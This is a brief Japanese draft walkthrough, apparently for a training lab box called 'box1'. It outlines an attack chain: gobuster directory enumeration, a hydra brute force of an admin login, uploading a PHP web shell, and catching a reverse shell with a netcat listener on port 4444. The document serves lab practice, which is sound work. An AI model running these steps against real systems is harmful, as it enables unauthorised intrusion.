# 01. box1 — gobuster → hydra → アップロード → リバースシェル

TODO（実装後に具体コマンドを埋める）:
1. gobuster でルート列挙 → `/admin-login` 発見
   `gobuster dir -u http://box1-web/ -w ~/wordlists/dirs-common.txt`
2. hydra で `/admin-login` をブルートフォース
3. ログイン → アップロード機能
4. `/admin` 配下を gobuster → `/admin/uploads`（一覧が見える）
5. `shell.php` をアップロード
6. 攻撃箱で `nc -lvnp 4444` → ブラウザで `http://localhost:8080/admin/uploads/shell.php` → シェル取得
